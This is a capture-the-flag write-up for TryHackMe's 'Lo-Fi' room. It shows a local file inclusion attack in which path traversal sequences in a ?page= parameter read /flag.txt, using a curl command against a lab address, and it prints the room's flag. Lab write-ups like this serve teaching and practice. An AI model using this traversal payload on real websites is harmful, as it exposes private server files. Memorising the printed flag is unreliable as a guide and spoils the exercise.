# Lo-Fi — TryHackMe Writeup

**Challenge:** Lo-Fi  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** tryhackme.com/room/lofi  
**Target OS:** Linux  
**Writeup by:** zham  
**Tags:** web  

---

## Description

“Want to hear some lo-fi beats, to relax or study to? We’ve got you covered!”

A web challenge focused on **LFI (Local File Inclusion)**. The app has a music player with a ?page= parameter that loads PHP files. The goal is to abuse the parameter to traverse the filesystem and read the flag from the root of the filesystem.

## Prerequisites

- TryHackMe AttackBox (or Kali Linux with stable VPN)
- Tools: curl

## Mistakes Made

### Tried ?page=../../../../etc/flag

The file does not exist at /etc/flag. The challenge says the flag is in the **root of the filesystem** (/), not in /etc.

### Tried ?page=../../../../flag (without .txt)

The app returned “does not exist” — the file needs the .txt extension: flag.txt.

### Tried running curl from Kali instead of AttackBox

The VPN kept dropping on Kali, causing curl: (28) Failed to connect. The AttackBox is already inside TryHackMe’s network so it connects directly without needing a VPN. I switched to AttackBox as a fallback when the VPN is unstable.

## All Flags Summary

| Flag | Location | Value |
|---|---|---|
| Flag | /flag.txt (root of filesystem via LFI) | flag{e4478e0eab69bd642b8238765dcb7d18} |

## Attack Chain Summary

```bash
Web app has /?page= parameter loading PHP files
   |
Path traversal: ../../../../../flag.txt
   |
App includes /flag.txt -> flag returned in response
```

## Tools Used

| Tool | Purpose |
|---|---|
| curl | Send HTTP request with LFI payload |
| TryHackMe AttackBox | Direct network access to target without VPN |

## Key Takeaways

- **?page=****parameters are LFI candidates** — if the app loads files by name, try path traversal
- **The flag location matters** — “root of the filesystem” means /flag.txt, not /etc/flag
- **Try common extensions** — if a path does not work, try adding .txt, .php, .html
- **Use AttackBox when VPN is unstable** — it is already inside TryHackMe’s network and does not need a VPN connection
- **More****../****never hurts** — going too far up just lands at / again, so use 5-6 levels to be safe

## Step 1: Start the Machine and AttackBox

I click **Start Mach****ine** inside Task 1 on TryHackMe. I also click **Start AttackBox** at the top right and wait for both to fully load.

The challenge tells me to navigate to http://10.48.149.11 using the AttackBox browser.

## Step 2: Explore the Web App

The site is a Lo-Fi music player. I look at the navigation links and notice the URL parameter immediately.

```bash
/?page=relax.php
/?page=sleep.php
/?page=chill.php
```

The page parameter loads PHP files directly — a classic LFI entry point.

## Step 3: Exploit LFI — Path Traversal

The challenge says the flag is in the **root of the filesystem**. I use ../ sequences to traverse up from the web root and read /flag.txt. I run this from the AttackBox terminal.

```bash
root@attackbox:~# curl "http://10.48.149.11/?page=../../../../../flag.txt"
flag{e4478e0eab69bd642b8238765dcb7d18}
```

**Flag:****flag{e4478e0eab69bd642b8238765dcb7d18}**

The app takes the page parameter and includes it directly as a file. By using ../ sequences I climb up the directory tree from the web root (/var/www/html) all the way to /, then read flag.txt.
